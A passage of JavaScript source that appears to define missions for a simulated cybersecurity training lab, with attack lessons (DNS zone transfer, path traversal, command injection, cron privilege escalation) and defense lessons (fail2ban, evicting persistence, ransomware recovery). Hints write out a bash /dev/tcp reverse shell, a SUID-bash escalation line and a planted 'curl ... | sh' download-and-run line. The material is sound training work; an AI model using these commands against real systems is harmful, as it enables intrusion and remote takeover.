      const doc = (n) => ({ [`/home/learner/shared/${n}`]: mine("Example data for this lesson.\n", { mode: n === this._open ? 438 : 416 }) });
      attacker(w, { files: { ...doc("payroll.csv"), ...doc("rota.txt"), ...doc("suppliers.txt"), "/home/learner/backup_key": mine("-----BEGIN OPENSSH PRIVATE KEY-----\nKEY-backup\n-----END OPENSSH PRIVATE KEY-----\n", { mode: 420 }) } });
      w.addHost({ name: "files01", ip: "10.10.10.30", dns: ["files.tayri.lab"], role: "File server", services: [{ name: "ssh" }], users: { backup: { keys: ["KEY-backup"] } }, files: { "/home/backup/vault.txt": { c: `${flag}
`, owner: "backup", mode: 0 } } });
      return START;
    },
    steps: [
      { do: "List the files in the `shared` folder with their permissions. Exactly one of them can be **changed by everybody** on this machine. Which one?", hint: "ls -l shared   Look for a w in the last group of three letters, as in -rw-rw-rw-.", ask: { accept() {
        return this._open;
      }, why: "The last three letters are for everybody else, and a w there means anyone can change the file.", nope: "Look at the last three letters of each line and find the one with a w." } },
      { do: "Close that file: the owner may read and write, the group may read, everybody else gets nothing.", hint: "Owner 4+2, group 4, others 0. So: chmod 640 shared/FILENAME", check: (p) => (p.host("tayri").fs.get(`/home/learner/shared/${p._mission._open}`)?.mode & 511) === 416 },
      { do: "Try to log in with the key you were given. SSH refuses to use it. Read the warning to see why.", hint: "ssh -i backup_key backup@files01   When it asks for a password instead, press Ctrl+C.", check: (p) => p.out(/UNPROTECTED PRIVATE KEY/, /ssh/) },
      { do: "A private key must be readable by its owner only. Fix the permissions of `backup_key`.", hint: "chmod 600 backup_key", check: (p) => (p.host("tayri").fs.get("/home/learner/backup_key")?.mode & 63) === 0 },
      { do: "Log in with the key.", hint: "ssh -i backup_key backup@files01", check: (p) => p.cmds.some((c3) => c3.now?.host === "files01" && c3.now?.user === "backup") },
      submitStep("There is a `vault.txt` in your new home folder, but even you cannot read it. You are its owner, so give yourself permission, read it, and submit the flag.", "chmod 600 vault.txt   then   cat vault.txt   then   submit FLAG{...}")
    ]
  }, {
    id: "term-services",
    track: "Foundations",
    level: 2,
    time: 12,
    title: "See what a machine is running",
    brief: `A running program is a **process**, and it has a number called a **PID**. A process that starts by itself and waits in the background to do a job, like a web server, is a **service**.

Knowing what normal looks like is how you notice what is not. Three commands cover most of it:

- \`ps aux\` and \`top\` list processes
- \`systemctl\` lists and controls services
- \`ss -tulpn\` lists the network ports that services listen on

Your machine is slow, and its status page stopped working. Find out why.`,
    build(w) {
      const flag = this._flag = flagFor("services");
      const port = this._port = String(rand(8100, 8900));
      const h2 = attacker(w, { services: [{ name: "status-page", product: "statuspage", version: "2.4", user: "www-data", port: +port, bind: "127.0.0.1", active: false, site: new PageSite({ "/": `<h1>All systems normal</h1>
<p>${flag}</p>
` }) }, { name: "print", product: "cupsd", version: "2.4.2", port: 631, bind: "127.0.0.1" }] });
      h2.proc("root", "/usr/sbin/rsyslogd -n", { cpu: 0.2 });
      h2.proc("learner", "/usr/bin/pipewire", { cpu: 0.4 });
      this._pid = String(h2.proc("www-data", "/var/tmp/.cache/mathd --threads 8 --quiet", { cpu: 97.4, mem: 31.2 }).pid);
      return START;
    },
    steps: [
      { do: "Something is eating the processor. Find the process that uses the most CPU. What is its **PID**?", hint: "top puts the busiest process first. The PID is the number in the first column.", ask: { accept() {
        return this._pid;
      }, why: "It also runs from a hidden folder in /var/tmp, which is a bad sign: real services live in /usr.", nope: "Run top and take the number in the first column of the first line." } },
      { do: "Stop it. It belongs to another user, so you need `sudo`.", hint: "sudo kill PID   with the number you just found", check: (p) => !p.host("tayri").procs.some((q) => /mathd/.test(q.cmd)) },
      { do: "Now the status page. List the services on this machine and find the one that is **inactive**.", hint: "systemctl   (without anything after it)", check: (p) => p.cmds.some((c3) => /^(sudo\s+)?systemctl( list-units)?$/.test(c3.line)) || p.ran(/systemctl status status-page/) },
      { do: "Start that service.", hint: "sudo systemctl start status-page", check: (p) => !!p.host("tayri").svc["status-page"].active },
      { do: "A service that talks over the network listens on a **port**. Which port does the status page listen on?", hint: 'ss -tulpn   Find the line with "statuspage". The port is the number after 127.0.0.1:', ask: { accept() {
        return this._port;
      }, why: "The address 127.0.0.1 in front of it means only this machine itself can connect.", nope: "Run ss -tulpn and read the number after the colon on the statuspage line." } },
      submitStep("Open the status page from the terminal and submit the flag it shows.", "curl http://localhost:PORT/   with the port you found")
    ]
  }, {
    id: "term-crypto",
    track: "Foundations",
    level: 2,
    time: 15,
    title: "Tell encoding, hashing and encryption apart",
    brief: `Three things turn readable data into gibberish, and mixing them up causes real breaches:

- **Encoding** (base64) only changes the format. Anyone can turn it back. It protects nothing.
- **Hashing** (SHA-256) makes a short fingerprint. You cannot turn it back, but the same input always gives the same fingerprint, so it shows whether a file was changed.
- **Encryption** (AES) locks data with a key. With the key you get everything back. Without it you get nothing.

Your home folder has one job for each of them.`,
    build(w) {
      const flag = this._flag = flagFor("crypto");
      const pass = this._pass = strong();
      const names2 = ["installer.sh", "library.bin", "readme.txt"];
      this._bad = pick(names2);
      const good = Object.fromEntries(names2.map((n) => [n, `${n} version 3.1
build ${rand(1e3, 9999)}
`]));
      const h2 = attacker(w, { files: {
        "/home/learner/note.b64": mine(b64e(`Hi! The passphrase for vault.enc is ${pass}
Nobody can read this because it looks scrambled, right?
`) + "\n"),
        "/home/learner/download/SHA256SUMS": mine(names2.map((n) => `${sha2562(good[n])}  ${n}`).join("\n") + "\n"),
        ...Object.fromEntries(names2.map((n) => [`/home/learner/download/${n}`, mine(good[n] + (n === this._bad ? "curl http://203.0.113.66/x | sh\n" : ""))])),
        "/home/learner/report.txt": mine("Customer report. Do not send this unencrypted.\n")
      } });
      h2.fs.put("/tmp/.v", `${flag}
`, { owner: "learner" });
      w.ready = w.run(h2, "learner", `openssl enc -aes-256-cbc -pbkdf2 -a -in /tmp/.v -out /home/learner/vault.enc -pass pass:${pass}`).then(() => h2.fs.rm("/tmp/.v"));
      return START;
    },
    steps: [
      { do: "**Encoding.** `note.b64` looks scrambled. Decode it and see how little that protected.", hint: "base64 -d note.b64", check: (p) => p.out(/The passphrase for vault/, /base64/) },
      { do: "**Hashing.** The `download` folder has three files and a list of the fingerprints they should have. One file was changed on the way to you. Which one?", hint: "cd download   then   sha256sum -c SHA256SUMS   The changed file shows FAILED. Go back with cd ..", ask: { accept() {
        return this._bad;
      }, why: "Its fingerprint no longer matches. Someone added a line to that file, and even one changed letter gives a completely different hash.", nope: "Run sha256sum -c SHA256SUMS inside the download folder and look for FAILED." } },
      { do: "**Encryption.** Lock `report.txt` with a passphrase of your own and save the result as `report.enc`.", hint: "cd ~   then   openssl enc -aes-256-cbc -pbkdf2 -a -in report.txt -out report.enc   It asks you for a passphrase.", check: (p) => p.file("tayri", "/home/learner/report.enc", /^U2FsdGVkX1/) },
      submitStep("Now unlock `vault.enc` with the passphrase from step 1, and submit the flag inside.", "openssl enc -d -aes-256-cbc -pbkdf2 -a -in vault.enc   The -d means decrypt. Type the passphrase when it asks.")
    ]
  }];

  // src/missions/packs/attack.js
  var ATTACK = [{
    id: "recon-dns",
    track: "Attack",
    level: 2,
    time: 14,
    title: "Let DNS give the network away",
    brief: `DNS is the phone book that turns names into addresses. A company usually has a second DNS server, and the two keep in step with a **zone transfer**: "send me the whole book."

A careful administrator lets only the second server ask for that. A careless one lets anybody, and then a single question reveals every machine, including the ones nobody was supposed to know about.

Your target is the domain \`tayri.lab\`.`,
    build(w) {
      const flag = this._flag = flagFor("zone-transfer");
      attacker(w);
      const ip = this._ip = `10.10.10.${rand(60, 99)}`;
      w.addHost({ name: "ns1", ip: "10.10.10.2", dns: ["ns1.tayri.lab"], role: "DNS server", services: [{ name: "dns", product: "BIND", version: "9.18", port: 53 }] });
      shopHost(w, { site: { secret: "nothing here" } });
      w.addHost({ name: "staging", ip, dns: ["staging-old.tayri.lab"], role: "Forgotten server", services: [{ name: "nginx", version: "1.14.0", site: new PageSite({ "/": "<h1>Staging</h1><p>Internal test copy. Do not link to this server.</p>", "/backup": '<h1>Index of /backup</h1><a href="/backup/deploy-notes.txt">deploy-notes.txt</a>', "/backup/deploy-notes.txt": { body: `Moved the shop to the new server. TODO: switch this one off.
${flag}
`, headers: { "Content-Type": "text/plain" } } }) }] });
      w.zone = { "tayri.lab": [["NS", "ns1.tayri.lab"], ["MX", "10 mail.tayri.lab"], ["TXT", "v=spf1 mx -all"]], "ns1.tayri.lab": [["A", "10.10.10.2"]], "shop.tayri.lab": [["A", "10.10.10.20"]], "www.tayri.lab": [["CNAME", "shop.tayri.lab"]], "mail.tayri.lab": [["A", "10.10.10.25"]], "staging-old.tayri.lab": [["A", ip]] };
      w.axfr = true;
      return START;
    },
    steps: [
      { do: "Find out which server is in charge of names for `tayri.lab`. Those are the **NS** records.", hint: "dig tayri.lab NS", check: (p) => p.out(/NS\s+ns1\.tayri\.lab/, /dig .*NS/i) },
      { do: "Ask that server for the entire zone. The request type is called **AXFR**.", hint: "dig @ns1.tayri.lab tayri.lab AXFR", check: (p) => p.out(/staging-old/, /axfr/i) },
      { do: "One of the names clearly was not meant for visitors. What is its **IP address**?", hint: "Look for a name that sounds like an old test machine.", ask: { accept() {
        return this._ip;
      }, why: "Old test copies are favourite targets: nobody updates them and nobody watches them.", nope: 'It is the address next to the name that contains "staging".' } },
      { do: "That machine runs a web server. Guess its hidden folders with **gobuster**.", hint: "gobuster dir -u http://staging-old.tayri.lab -w /usr/share/wordlists/dirs.txt", check: (p) => p.out(/\/backup\s+\(Status: 200/, /gobuster/) },
      submitStep("Look inside the folder you found, read the file in it, and submit the flag.", "curl http://staging-old.tayri.lab/backup   shows the file name. Then curl http://staging-old.tayri.lab/backup/deploy-notes.txt")
    ]
  }, {
    id: "web-lfi",
    track: "Attack",
    level: 3,
    time: 16,
    title: "Read files the website never offered",
    brief: `The shop lets visitors download product manuals with a link like \`/download?file=stove.txt\`. The server takes that name and glues it to the end of a folder path.

But \`..\` means "one folder up". If the server does not check for it, you can walk out of the manuals folder and into the rest of the machine. This is called **path traversal**.

Reading files sounds harmless. Follow it to the end and see where it leads. The target is \`shop.tayri.lab\`.`,
    build(w) {
      const flag = this._flag = flagFor("traversal");
      const pass = this._pass = strong(), user = this._user = pick(["martin", "elena", "yusuf", "ingrid"]);
      attacker(w);
      shopHost(w, { site: { secret: "nothing here" }, users: { [user]: { pass, gecos: "Web developer" } }, files: { "/var/www/shop/config.php": { c: `<?php
// ${user}: same password as my login, will change it later
$db_host = "10.10.20.30";
$db_user = "shop";
$db_pass = "${pass}";
`, owner: "www-data", mode: 416 }, [`/home/${user}/flag.txt`]: { c: `${flag}
`, owner: user, mode: 384 } } });
      detectors(w);
      customers(w);
      return START;
    },
    steps: [
      { do: "Use the download link the normal way first, to see what it does.", hint: 'curl "http://shop.tayri.lab/download?file=stove.txt"', check: (p) => p.out(/Gas stove manual/, /download/) },
      { do: "Now climb out of the manuals folder and read `/etc/passwd`, the list of users on the machine. The manuals are four folders deep.", hint: 'curl "http://shop.tayri.lab/download?file=../../../../etc/passwd"', check: (p) => p.out(/root:x:0:0/, /download.*\.\.\//) },
      { do: "Most lines in that file are system accounts. Which **user name** belongs to a real person?", hint: "People have a home folder under /home and a real shell, /bin/bash, at the end of the line.", ask: { accept() {
        return this._user;
      }, why: "Now you know a login name.", nope: "Look for the line with /home/ in it." } },
      { do: "Web apps keep their database password in a settings file. This one is `config.php`, one folder above the manuals. Read it.", hint: 'curl "http://shop.tayri.lab/download?file=../config.php"', check: (p) => p.out(/db_pass/, /download.*config\.php/) },
      { do: "People reuse passwords. Try the one you found with the user name you found, over SSH.", hint: "ssh USER@shop.tayri.lab   with the password from $db_pass", check: (p) => p.cmds.some((c3) => c3.now?.host === "web01" && c3.now?.user === p._mission._user) },
      submitStep("A download link just gave you a login. Read `flag.txt` and submit the flag.", "cat flag.txt")
    ]
  }, {
    id: "web-cmdi",
    track: "Attack",
    level: 4,
    time: 18,
    title: "Turn a ping page into a shell",
    brief: `The shop has a forgotten admin tool at \`/admin/ping\`. You give it a host name, and the server runs the \`ping\` program with whatever you typed.

On a command line, \`;\` ends one command and starts the next. If the page passes your text straight on, you can add a command of your own. That is **command injection**.

The usual next move is a **reverse shell**: you wait on your machine with \`nc\`, and make the server connect back to you. Firewalls often block connections coming in, but allow connections going out.

You need **two terminals** for this one. Open the second with **Super+Enter**.`,
    build(w) {
      const flag = this._flag = flagFor("injection");
      attacker(w);
      shopHost(w, { site: { openPing: true, secret: "nothing here" }, files: { "/var/www/flag.txt": { c: `${flag}
`, owner: "www-data", mode: 384 } } });
      detectors(w);
      customers(w);
      return START;
    },
    steps: [
      { do: "Use the tool the way it was meant to be used: ping `127.0.0.1`. The page shows the exact command it ran.", hint: 'curl -d "host=127.0.0.1" http://shop.tayri.lab/admin/ping', check: (p) => p.out(/ping -c 1 127\.0\.0\.1/, /admin\/ping/) },
      { do: "Add a second command after the address: `id`, which prints the user you are running as.", hint: 'curl -d "host=127.0.0.1; id" http://shop.tayri.lab/admin/ping', check: (p) => p.out(/uid=33\(www-data\)/, /admin\/ping/) },
      { do: "Now get ready to catch a connection. In a second terminal (**Super+Enter**), listen on port 4444 and leave it running.", hint: "nc -lvnp 4444", check: (p) => p.w.listeners.has("10.10.14.5:4444") || p.w.data.revshell },
      { do: "Back in the first terminal, inject a command that connects a shell to your machine, `10.10.14.5`, port 4444.", hint: `curl --data-urlencode "host=127.0.0.1; bash -c 'bash -i >& /dev/tcp/10.10.14.5/4444 0>&1'" http://shop.tayri.lab/admin/ping`, check: (p) => p.w.data.revshell },
      submitStep("Look at the terminal with nc: its prompt changed, and you are now on the web server. Read `/var/www/flag.txt` there and submit the flag.", "cat /var/www/flag.txt")
    ]
  }, {
    id: "privesc-cron",
    track: "Attack",
    level: 4,
    time: 18,
    title: "Get root to run your script",
    brief: `**cron** runs jobs on a schedule. Many of those jobs run as **root**, the all-powerful user.

That is safe as long as only root can change what they run. If an ordinary user can edit the script, that user decides what root does next.

You are logged in as **deploy** on the web server (password \`dragon2025\`). No sudo this time. In this lab the job runs every few seconds, so you do not have to wait long.`,
    build(w) {
      const flag = this._flag = flagFor("cron-root");
      attacker(w);
      const h2 = shopHost(w, { users: { deploy: { pass: "dragon2025" } }, site: { secret: "nothing here" }, files: { "/etc/cron.d/backup": { c: "# nightly copy of the shop (every minute while we test it)\n* * * * * root /opt/backup/backup.sh\n" }, "/etc/cron.d/cleanup": { c: "30 3 * * 0 root /opt/backup/rotate.sh\n" }, "/opt/backup/backup.sh": { c: "#!/bin/bash\ncp /etc/shop/shop.conf /opt/backup/shop.conf.bak\n", mode: 511 }, "/opt/backup/rotate.sh": { c: "#!/bin/bash\nrm -f /opt/backup/old.bak\n", mode: 493 }, "/root/root.txt": rootOnly(`${flag}
`) } });
      cron(w, h2, 9e3);
      return { ...START, autorun: "ssh deploy@shop.tayri.lab", autoAnswers: ["dragon2025"] };
    },
    steps: [
      { do: "Read the scheduled jobs in `/etc/cron.d`. The word before the command is the user that runs it.", hint: "cat /etc/cron.d/*", check: (p) => p.out(/root \/opt\/backup\/backup\.sh/, /cron/) },
      { do: "Two scripts run as root. Which one can **you** change? Answer with its file name.", hint: "ls -l /opt/backup   Look for a w in the last group of three letters.", ask: { accept: ["backup.sh", "/opt/backup/backup.sh"], why: "It is writable by everybody, and root runs it.", nope: "Compare the last three letters of the two .sh files in ls -l /opt/backup." } },
      { do: "Add a line to that script. It should make a copy of bash and set the **SUID** bit on it, so the copy always runs as its owner, root.", hint: `echo 'cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash' >> /opt/backup/backup.sh`, check: (p) => /rootbash|4755|\+s|sudoers|\/root/.test(p.file("web01", "/opt/backup/backup.sh")) },
      { do: "Wait a few seconds for cron to run it, then check that your copy is there. The `s` in its permissions is the SUID bit.", hint: "ls -l /tmp   Repeat it until rootbash appears.", check: (p) => p.out(/rws.*rootbash/, /ls/) },
      { do: "Start your copy. The `-p` tells bash to keep the borrowed identity.", hint: "/tmp/rootbash -p", check: (p) => p.cmds.some((c3) => c3.now?.host === "web01" && c3.now?.user === "root") },
      submitStep("You are root. Read `/root/root.txt` and submit the flag.", "cat /root/root.txt")
    ]
  }];
  ATTACK.find((m2) => m2.id === "web-cmdi").build = /* @__PURE__ */ ((b) => function(w) {
    w.on((e) => {
      if (e.type === "revshell") w.data.revshell = true;
    });
    return b.call(this, w);
  })(ATTACK.find((m2) => m2.id === "web-cmdi").build);

  // src/missions/packs/defense.js
  var SOC = { entry: { host: "soc", user: "analyst" } };
  var check = "Run labcheck. It lists anything that is still open, and gives you the flag when all is well. Then submit it.";
  var DEFENSE = [{
    id: "def-brute",
    track: "Defense",
    level: 2,
    time: 15,
    title: "Ban password guessers automatically",
    brief: `Right now, someone is guessing SSH passwords on **web01**, one try after another. You could block that address by hand, but tomorrow there will be another one.

**fail2ban** does it for you. It reads the login log, counts the failures from each address, and bans an address that fails too often. It is installed on web01 but switched off, and its limit is set far too high.

The balance matters: too strict, and you lock out a colleague who mistypes twice. You work from the SOC console and log in to web01 with \`ssh ops@web01\`.`,
    build(w) {
      const flag = this._flag = flagFor("fail2ban");
      const bad = this._bad = `203.0.113.${rand(40, 220)}`;
      soc(w);
      const h2 = shopHost(w, { ips: ["10.10.10.20", "10.10.20.20"], users: { ...opsUser, deploy: { pass: strong() }, nora: { pass: strong() } }, sudoers: opsSudo, services: [{ name: "fail2ban", product: "fail2ban", version: "1.0.2", active: false, enabled: false }], files: { "/etc/fail2ban/jail.local": { c: "[sshd]\nenabled = true\n# ban an address after this many failed logins\nmaxretry = 500\nbantime = 1h\n" } } });
      detectors(w);
      customers(w);
      const guess = (ip, u) => {
        if (w.reach(ip, "10.10.10.20", 22).state === "open") h2.sshAuth(u, { pass: "guess" + rand(1, 9999) }, ip);
      };
      const t2 = Date.now() - 4e5;
      for (let i = 0; i < 24; i++) w.log(h2, "auth", `sshd[${3e3 + i}]: Failed password for ${pick(["deploy", "root"])} from ${bad} port ${41e3 + i} ssh2`, { ip: bad, user: "deploy", type: "ssh_fail", sev: "low", t: t2 + i * 9e3 });
      for (let i = 0; i < 2; i++) w.log(h2, "auth", `sshd[${3100 + i}]: Failed password for nora from 198.51.100.27 port ${42e3 + i} ssh2`, { ip: "198.51.100.27", user: "nora", type: "ssh_fail", sev: "low", t: t2 + 23e4 + i * 4e3 });
      w.log(h2, "auth", "sshd[3103]: Accepted password for nora from 198.51.100.27 port 42007 ssh2", { ip: "198.51.100.27", user: "nora", type: "ssh_ok", t: t2 + 24e4 });
      w.every(2500, () => {
        if (!h2.fw.bans.has(bad)) guess(bad, "deploy");
        else if (w.data.slow = !w.data.slow) guess(`203.0.113.${rand(221, 250)}`, "deploy");
      });
      this._flagText = flag;
      return { ...SOC, siem: true };
    },
    audit(w) {
      const h2 = w.hosts.web01, n = +h2.parseConf("/etc/fail2ban/jail.local").maxretry;
      return [[!!h2.svc.fail2ban.active, "fail2ban is running"], [n >= 3 && n <= 10, `an address is banned after 3 to 10 failures (now: ${n || "?"})`], [h2.fw.bans.has(this._bad), "the guessing address is banned"], [!h2.fw.bans.has("198.51.100.27"), "nora, who only mistyped, is not banned"], [h2.sshConf.passwordauthentication === "no", "SSH accepts keys only, and was restarted"]];
    },
    steps: [
      { do: "Log in to web01 and count the failed logins per address in `/var/log/auth.log`. Which **address** is guessing passwords?", hint: `ssh ops@web01   then   sudo grep "Failed password" /var/log/auth.log | grep -o "from [0-9.]*" | sort | uniq -c | sort -rn`, ask: { accept() {
        return this._bad;
      }, why: "The other address failed twice and then got in. That is a colleague with a typo, not an attack.", nope: "It is the address with the highest count." } },
      { do: "Set the limit in `/etc/fail2ban/jail.local` to **5** failures.", hint: `sudo sed -i 's/maxretry = 500/maxretry = 5/' /etc/fail2ban/jail.local`, check: (p) => {
        const n = +p.host("web01").parseConf("/etc/fail2ban/jail.local").maxretry;
        return n >= 3 && n <= 10;
      } },
      { do: "Start fail2ban, and set it to start by itself after a reboot.", hint: "sudo systemctl enable --now fail2ban", check: (p) => p.host("web01").svc.fail2ban.active && p.host("web01").svc.fail2ban.enabled },
      { do: "Give it a few seconds, then ask fail2ban who it has banned.", hint: "sudo fail2ban-client status sshd   Repeat it until the address appears in the banned list.", check: (p) => p.out(new RegExp(`Banned IP list:.*${p._mission._bad.replace(/\./g, "\\.")}`), /fail2ban-client/) },
      { do: "New addresses are already taking over, each trying only once or twice to stay under your limit. Bans slow them down but do not end it. Turn off **password logins** completely, so there is nothing left to guess.", hint: `sudo sed -i 's/^PasswordAuthentication yes/PasswordAuthentication no/' /etc/ssh/sshd_config   then   sudo systemctl restart ssh`, check: (p) => p.host("web01").sshConf.passwordauthentication === "no" },
      submitStep("Check your work and submit the flag.", check)
    ]
  }, {
    id: "def-persist",
    track: "Defense",
    level: 4,
    time: 20,
    title: "Throw an intruder out for good",
    brief: `An attacker got into **web01** last night. The hole they came through is already closed, but they are still inside.

Intruders expect to be found, so they leave themselves ways back in. That is called **persistence**. If you remove only what you see first, it comes back within seconds.

There are **four** things to find: a running program, whatever restarts it, a hidden administrator account, and a login key. Log in with \`ssh ops@web01\`.`,
    build(w) {
      const flag = this._flag = flagFor("evicted");
      const ip = this._c2 = `203.0.113.${rand(20, 200)}`;
      soc(w);
      const h2 = shopHost(w, { ips: ["10.10.10.20", "10.10.20.20"], users: { ...opsUser, support: { uid: 0, home: "/var/lib/.support", pass: strong() } }, sudoers: opsSudo, files: { "/etc/cron.d/man-db-sync": { c: "# do not remove\n* * * * * root /usr/local/lib/.sync.sh\n" }, "/usr/local/lib/.sync.sh": { c: `#!/bin/bash
# start the agent again if it is gone
/usr/local/lib/.agent --connect ${ip}:443
`, mode: 493 }, "/etc/cron.d/logrotate": { c: "25 6 * * * root /usr/sbin/logrotate /etc/logrotate.conf\n" } } });
      h2.fs.append("/home/ops/.ssh/authorized_keys", "ssh-ed25519 KEY-visitor-7731 root@kali\n");
      detectors(w);
      customers(w);
      const alive = () => h2.procs.some((p) => p.agent);
      const start = () => {
        const p = h2.proc("root", `/usr/local/lib/.agent --connect ${ip}:443`, { agent: true, cpu: 1.1 });
        h2.conns.push({ pid: p.pid, local: `10.10.10.20:${rand(4e4, 6e4)}`, peer: `${ip}:443`, prog: ".agent" });
        w.emit("net", { host: h2.name });
      };
      start();
      w.on((e) => {
        if (e.type === "kill" && e.proc.agent) w.data.killed = true;
      });
      this._alive = alive;
      w.every(5e3, () => {
        if (alive()) return;
        const job = h2.fs.list("/etc/cron.d").some((f2) => /^[^#]*\.sync\.sh/m.test(h2.fs.read("/etc/cron.d/" + f2)));
        if (job && h2.fs.get("/usr/local/lib/.sync.sh")) {
          start();
          w.data.back = true;
          w.log(h2, "sys", "CRON[4471]: (root) CMD (/usr/local/lib/.sync.sh)", { user: "root", type: "cron" });
        }
      });
      return SOC;
    },
    audit(w) {
      const h2 = w.hosts.web01, keys = h2.fs.read("/home/ops/.ssh/authorized_keys");
      return [[!this._alive(), `no program is connected to ${this._c2}`], [!h2.fs.list("/etc/cron.d").some((f2) => /^[^#]*\.sync\.sh/m.test(h2.fs.read("/etc/cron.d/" + f2))), "nothing starts it again"], [Object.values(h2.users).filter((u) => u.uid === 0).length === 1, "root is the only administrator account"], [!/7731/.test(keys), "the foreign SSH key is gone"], [keys.includes(SOC_KEY), "your own SSH key still works"]];
    },
    steps: [
      { do: "Look at the open connections on web01. One program keeps a line open to an outside machine that is not a customer or your console. What is the outside **IP address**?", hint: "ssh ops@web01   then   sudo ss -tnp   Look for a program that is not sshd.", ask: { accept() {
        return [this._c2, `${this._c2}:443`];
      }, why: "It uses port 443 so that it looks like ordinary web traffic.", nope: 'Read the "Peer Address" of the line whose process is not sshd.' } },
      { do: "Stop that program. Then wait a few seconds and look again.", hint: "The pid is on the same line: sudo kill PID   then   sudo ss -tnp   It comes back with a new number.", check: (p) => p.w.data.killed },
      { do: "It came back, so something restarts it. Scheduled jobs are the usual suspect. Remove the job, and then stop the program for the last time.", hint: "cat /etc/cron.d/*   shows the jobs. sudo rm /etc/cron.d/man-db-sync   then   sudo pkill -f .agent", check: (p) => {
        const m2 = p._mission, h2 = p.host("web01");
        return p.w.data.killed && !m2._alive() && !h2.fs.list("/etc/cron.d").some((f2) => /^[^#]*\.sync\.sh/m.test(h2.fs.read("/etc/cron.d/" + f2)));
      } },
      { do: "Every account with user number **0** is an administrator, whatever it is called. There should be only one, root. Find the other and delete it.", hint: `awk -F: '$3 == 0 {print $1}' /etc/passwd   then   sudo userdel -r NAME`, check: (p) => Object.values(p.host("web01").users).filter((u) => u.uid === 0).length === 1 },
      { do: "Last one: the attacker added their own key to the `ops` account, so they can log in without a password. Remove that line, and keep yours.", hint: `cat ~/.ssh/authorized_keys   Yours is KEY-soc. Then: sed -i '/kali/d' ~/.ssh/authorized_keys`, check: (p) => {
        const k = p.file("web01", "/home/ops/.ssh/authorized_keys");
        return !/7731/.test(k) && k.includes(SOC_KEY);
      } },
      submitStep("Check that nothing is left, and submit the flag.", check)
    ]
  }, {
    id: "def-ransom",
    track: "Defense",
    level: 3,
    time: 18,
    title: "Stop ransomware and get the files back",
    brief: `**Ransomware** encrypts files and demands money for the key. It is happening now: files on the server **files01** are being locked one by one.

The order in which you act matters. First cut the source off from the network, because every second costs files. Then see what is lost. Then restore, but only from a backup you have **checked**, because the newest backup may already contain locked files.

You work from the SOC console. \`isolate HOST\` cuts a machine off, and \`ssh ops@files01\` gets you onto the file server.`,
    build(w) {
      const flag = this._flag = flagFor("recovered");
      const src = this._src = pick(["ws04", "ws07", "ws11"]), who = pick(["dana", "oleg", "priya"]);
      soc(w);
      const names2 = ["budget.xlsx", "contracts.docx", "customers.csv", "designs.svg", "invoices.xlsx", "minutes.docx", "payroll.xlsx", "plan.docx", "prices.csv", "roadmap.docx"];
      const body = Object.fromEntries(names2.map((n) => [n, `${n}
record ${rand(1e4, 99999)}
`]));
      this._body = body;
      const lock = (n) => `LOCKED ${sha2562(n + this._flag)}
`;
      const files = {};
      const day = (d, bad) => {
        const L2 = names2.map((n) => [n, bad.includes(n)]);
        L2.forEach(([n, b]) => files[`/backup/${d}/${n}`] = b ? lock(n) : body[n]);
        files[`/backup/${d}/SHA256SUMS`] = names2.map((n) => `${sha2562(body[n])}  ${n}`).join("\n") + "\n";
      };
      const DAYS = this._days = pick([["monday", "tuesday", "wednesday"], ["tuesday", "wednesday", "thursday"]]);
      day(DAYS[0], []);
      day(DAYS[1], []);
      day(DAYS[2], names2.slice(2, 6));
      names2.forEach((n) => files[`/srv/share/${n}`] = body[n]);
      const h2 = w.addHost({ name: "files01", ips: ["10.10.10.30", "10.10.20.30"], dns: ["files.tayri.lab"], role: "File server", users: { ...opsUser }, sudoers: opsSudo, services: [{ name: "ssh" }, { name: "smb", port: 445, product: "Samba", version: "4.17.12" }], files });
      ["ws04", "ws07", "ws11"].forEach((n) => w.addHost({ name: n, ip: `10.10.20.${70 + +n.slice(2)}`, role: "Office computer", services: [] }));
      detectors(w);
      const ip = w.hosts[src].ips[0];
      const others = ["ws04", "ws07", "ws11"].filter((n) => n !== src);
      let k = 0;
      for (const n of others) w.log(h2, "sys", `smbd: open plan.docx by ${n} (${w.hosts[n].ips[0]})`, { type: "share", ip: w.hosts[n].ips[0] });
      const hit = () => {
        if (w.hosts[src].isolated || h2.isolated || w.data.stopped) {
          w.data.stopped = true;
          return;
        }
        const n = names2[k];
        if (!n || !h2.fs.get("/srv/share/" + n)) {
          if (n) k++;
          return;
        }
        h2.fs.rm("/srv/share/" + n);
        h2.fs.put(`/srv/share/${n}.locked`, lock(n));
        if (!k) h2.fs.put("/srv/share/README-PAY-US.txt", "Your files are locked. Send 3 coins to get them back.\n");
        k++;
        w.log(h2, "sys", `smbd: rename ${n} -> ${n}.locked by ${who} on ${src} (${ip})`, { type: "encrypt", ip, user: who, sev: "high" });
      };
      hit();
      hit();
      hit();
      w.every(8e3, hit);
      return { ...SOC, siem: true };
    },
    audit(w) {
      const h2 = w.hosts.files01, B = Object.entries(this._body);
      return [[!!w.hosts[this._src].isolated, `${this._src} is cut off from the network`], [!h2.fs.list("/srv/share").some((f2) => /\.locked$/.test(f2)), "no locked files are left in /srv/share"], [B.every(([n, c3]) => h2.fs.read("/srv/share/" + n) === c3), "all 10 files are back with their right content"]];
    },
    steps: [
      { do: "Find the machine that is locking the files. Open the **Log Search** window on workspace 2 (**Super+2**) and search for `type:encrypt`. Which **computer name** does it come from?", hint: 'Each line ends with "by USER on COMPUTER". From the terminal: ssh ops@files01 "sudo grep locked /var/log/syslog"', ask: { accept() {
        const w = this._w;
        return [this._src, w?.hosts[this._src].ips[0]].filter(Boolean);
      }, why: "Now be quick: it is still going.", nope: "It looks like ws and two digits, near the end of each line." } },
      { do: "Cut that computer off from the network. Do not switch it off: its memory is evidence.", hint: "On the soc console: sudo isolate COMPUTER", check: (p) => !!p.host(p._mission._src).isolated },
      { do: "Log in to files01 and look at the damage in `/srv/share`.", hint: "ssh ops@files01   then   ls /srv/share", check: (p) => p.out(/\.locked/, /ls.*srv\/share|^ls/) },
      { do: "The backups are in `/backup`, one folder per day, each with a list of correct fingerprints. Check them. Which **day** is the newest backup that is completely intact?", hint: "cd /backup/monday   then   sha256sum -c SHA256SUMS   and the same for the other days (ls /backup). Any FAILED line means that backup is spoiled.", ask: { accept() {
        return this._days[1];
      }, why: "The last backup ran while files were already being locked, so it saved locked files.", nope: "You need the latest day on which every single file says OK." } },
      { do: "Remove the locked files and copy the good backup into the share.", hint: "sudo rm /srv/share/*.locked   then   sudo cp /backup/DAY/* /srv/share/", check: (p) => p._mission.audit(p.w).slice(1).every((r) => r[0]) },
      submitStep("Check the result and submit the flag.", check)
    ]
  }];
  {
